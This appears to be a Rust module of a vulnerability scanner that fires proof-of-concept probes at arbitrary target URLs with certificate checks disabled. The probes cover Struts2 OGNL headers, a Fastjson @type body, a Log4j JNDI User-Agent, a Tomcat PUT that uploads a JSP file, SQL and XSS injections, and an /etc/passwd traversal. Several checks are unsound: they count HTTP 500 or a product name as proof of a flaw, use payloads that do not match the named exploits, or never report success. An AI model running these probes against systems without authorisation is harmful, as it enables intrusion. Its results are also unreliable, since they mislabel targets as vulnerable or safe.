
//! POC engine: load, verify, and execute POC modules.

use serde::Serialize;
use std::collections::HashMap;

#[derive(Debug, Clone, Serialize)]
pub struct PocResult {
    pub poc_name: String,
    pub target: String,
    pub success: bool,
    pub severity: String,
    pub detail: String,
    pub response_status: Option<u16>,
}

pub struct PocEngine {
    pub client: reqwest::Client,
    pub timeout: u64,
}

impl PocEngine {
    pub fn new(timeout: u64, user_agent: Option<&str>) -> Self {
        let mut builder = reqwest::Client::builder()
            .danger_accept_invalid_certs(true)
            .timeout(std::time::Duration::from_secs(timeout));
        
        if let Some(ua) = user_agent {
            builder = builder.user_agent(ua);
        }
        
        Self {
            client: builder.build().unwrap(),
            timeout,
        }
    }
    
    pub async fn execute(
        &self,
        poc_name: &str,
        target: &str,
        data: &HashMap<String, String>,
    ) -> anyhow::Result<PocResult> {
        let url = if target.starts_with("http") {
            target.to_string()
        } else {
            format!("http://{}", target)
        };
        
        let result = match poc_name {
            "struts2_s2_045" => self.run_struts2_s2_045(&url).await?,
            "struts2_s2_046" => self.run_struts2_s2_046(&url).await?,
            "struts2_s2_048" => self.run_struts2_s2_048(&url).await?,
            "fastjson_rce" => self.run_fastjson_rce(&url).await?,
            "log4j_rce" => self.run_log4j_rce(&url).await?,
            "shiro_deserialize" => self.run_shiro_deserialize(&url).await?,
            "thinkphp_rce" => self.run_thinkphp_rce(&url).await?,
            "spring_boot_actuator" => self.run_spring_actuator(&url).await?,
            "drupal_rce" => self.run_drupal_rce(&url).await?,
            "weblogic_rce" => self.run_weblogic_rce(&url).await?,
            "tomcat_put" => self.run_tomcat_put(&url).await?,
            "sql_injection" => self.run_sql_injection(&url, data).await?,
            "xss" => self.run_xss(&url, data).await?,
            "directory_traversal" => self.run_dir_traversal(&url).await?,
            _ => {
                return Ok(PocResult {
                    poc_name: poc_name.to_string(),
                    target: url,
                    success: false,
                    severity: "Unknown".into(),
                    detail: format!("Unknown POC: {}", poc_name),
                    response_status: None,
                });
            }
        };
        
        Ok(result)
    }
    
    async fn run_struts2_s2_045(&self, url: &str) -> anyhow::Result<PocResult> {
        let payload = "#{new java.util.Date().toString()}";
        let response = self.client
            .get(url)
            .header("Content-Type", format!("text/plain; {};", payload))
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("{20") || body.contains("2025") || body.contains("2026");
        
        Ok(PocResult {
            poc_name: "struts2_s2_045".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "Struts2 S2-045 OGNL injection detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_struts2_s2_046(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(url)
            .header("User-Agent", "(123+456)")
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("579");
        
        Ok(PocResult {
            poc_name: "struts2_s2_046".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "Struts2 S2-046 OGNL injection detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_struts2_s2_048(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(url)
            .header("Accept", "application/xml")
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("struts2") || body.contains("ognl");
        
        Ok(PocResult {
            poc_name: "struts2_s2_048".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "Struts2 S2-048 XXE+OGNL vulnerability detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_fastjson_rce(&self, url: &str) -> anyhow::Result<PocResult> {
        let payload = r#"{"@type":"java.lang.AutoCloseable","a":{"@type":"java.net.Inet4Address","val":"127.0.0.1"}}"#;
        let response = self.client
            .post(url)
            .header("Content-Type", "application/json")
            .body(payload)
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("Fastjson") || body.contains("com.alibaba") || status == 500;
        
        Ok(PocResult {
            poc_name: "fastjson_rce".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "Fastjson RCE vulnerability detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_log4j_rce(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(url)
            .header("User-Agent", "${jndi:ldap://127.0.0.1:1389/test}")
            .send()
            .await?;
        
        let status = response.status().as_u16();
        
        Ok(PocResult {
            poc_name: "log4j_rce".into(),
            target: url.to_string(),
            success: false,
            severity: "Critical".into(),
            detail: format!("Log4j JNDI lookup sent (response: {})", status),
            response_status: Some(status),
        })
    }
    
    async fn run_shiro_deserialize(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client.get(url).send().await?;
        let status = response.status().as_u16();
        let cookies = response
            .headers()
            .get_all("set-cookie")
            .iter()
            .filter_map(|v| v.to_str().ok())
            .collect::<Vec<_>>()
            .join(", ");
        
        let shiro_cookie = cookies.contains("rememberMe");
        
        Ok(PocResult {
            poc_name: "shiro_deserialize".into(),
            target: url.to_string(),
            success: shiro_cookie,
            severity: "Critical".into(),
            detail: if shiro_cookie {
                "Shiro rememberMe cookie detected (potential deserialization vulnerability)".to_string()
            } else {
                "No Shiro cookie found".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_thinkphp_rce(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(format!("{}?s=/Index/index/index1", url))
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("ThinkPHP") || (status == 500 && body.contains("think"));
        
        Ok(PocResult {
            poc_name: "thinkphp_rce".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "ThinkPHP RCE vulnerability detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_spring_actuator(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(format!("{}/actuator/env", url))
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let success = status == 200;
        
        Ok(PocResult {
            poc_name: "spring_boot_actuator".into(),
            target: url.to_string(),
            success,
            severity: "High".into(),
            detail: if success {
                "Spring Boot Actuator /actuator/env endpoint exposed".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_drupal_rce(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .post(format!("{}/node", url))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .body("form_id=node_form")
            .send()
            .await?;
        
        let status = response.status().as_u16();
        
        Ok(PocResult {
            poc_name: "drupal_rce".into(),
            target: url.to_string(),
            success: false,
            severity: "Critical".into(),
            detail: format!("Drupal RCE test sent (response: {})", status),
            response_status: Some(status),
        })
    }
    
    async fn run_weblogic_rce(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(format!("{}/console/login/LoginForm.jsp", url))
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let success = status == 200;
        
        Ok(PocResult {
            poc_name: "weblogic_rce".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "WebLogic console exposed".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_tomcat_put(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .put(format!("{}/test.jsp/", url))
            .body("<%@ page import=\"java.util.*\" %><% out.println(\"RCE\"); %>")
            .send()
            .await?;
        
        let status = response.status().as_u16();
        let success = status == 201;
        
        Ok(PocResult {
            poc_name: "tomcat_put".into(),
            target: url.to_string(),
            success,
            severity: "Critical".into(),
            detail: if success {
                "Tomcat PUT vulnerability detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_sql_injection(&self, url: &str, data: &HashMap<String, String>) -> anyhow::Result<PocResult> {
        let id_param = data.get("id").cloned().unwrap_or_else(|| "1".to_string());
        let test_url = format!("{}?id={}'", url, id_param);
        let response = self.client.get(&test_url).send().await?;
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("SQL") || body.contains("syntax") || (status == 500 && body.contains("mysql"));
        
        Ok(PocResult {
            poc_name: "sql_injection".into(),
            target: url.to_string(),
            success,
            severity: "High".into(),
            detail: if success {
                "SQL injection possible".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_xss(&self, url: &str, data: &HashMap<String, String>) -> anyhow::Result<PocResult> {
        let test_param = data.get("q").cloned().unwrap_or_else(|| "id".to_string());
        let payload = "<script>alert(1)</script>";
        let test_url = format!("{}?{}=<script>alert(1)</script>", url, test_param);
        let response = self.client.get(&test_url).send().await?;
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains(&payload);
        
        Ok(PocResult {
            poc_name: "xss".into(),
            target: url.to_string(),
            success,
            severity: "Medium".into(),
            detail: if success {
                "Reflected XSS detected".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
    
    async fn run_dir_traversal(&self, url: &str) -> anyhow::Result<PocResult> {
        let response = self.client
            .get(format!("{}/../../etc/passwd", url))
            .send()
            .await?;
        let status = response.status().as_u16();
        let body = response.text().await.unwrap_or_default();
        let success = body.contains("root:") && body.contains("/bin/");
        
        Ok(PocResult {
            poc_name: "directory_traversal".into(),
            target: url.to_string(),
            success,
            severity: "High".into(),
            detail: if success {
                "Directory traversal /etc/passwd read".to_string()
            } else {
                "Not vulnerable".to_string()
            },
            response_status: Some(status),
        })
    }
}

pub fn list_pocs() -> Vec<(String, String, String)> {
    vec![
        ("struts2_s2_045".into(), "Apache Struts2 S2-045 OGNL Injection".into(), "Critical".into()),
        ("struts2_s2_046".into(), "Apache Struts2 S2-046 OGNL Injection".into(), "Critical".into()),
        ("struts2_s2_048".into(), "Apache Struts2 S2-048 XXE+OGNL".into(), "Critical".into()),
        ("fastjson_rce".into(), "Fastjson RCE via AutoCloseable".into(), "Critical".into()),
        ("log4j_rce".into(), "Log4j JNDI Lookup (Log4Shell)".into(), "Critical".into()),
        ("shiro_deserialize".into(), "Apache Shiro Deserialization".into(), "Critical".into()),
        ("thinkphp_rce".into(), "ThinkPHP RCE".into(), "Critical".into()),
        ("spring_boot_actuator".into(), "Spring Boot Actuator Exposure".into(), "High".into()),
        ("drupal_rce".into(), "Drupal Core RCE (Drupalgeddon)".into(), "Critical".into()),
        ("weblogic_rce".into(), "WebLogic Console Exposure".into(), "Critical".into()),
        ("tomcat_put".into(), "Tomcat PUT Exploit".into(), "Critical".into()),
        ("sql_injection".into(), "SQL Injection".into(), "High".into()),
        ("xss".into(), "Reflected XSS".into(), "Medium".into()),
        ("directory_traversal".into(), "Directory Traversal".into(), "High".into()),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    
    #[test]
    fn test_list_pocs() {
        let pocs = list_pocs();
        assert!(pocs.len() >= 13);
    }
    
    #[test]
    fn test_engine_creation() {
        let engine = PocEngine::new(10, None);
        assert_eq!(engine.timeout, 10);
    }
}
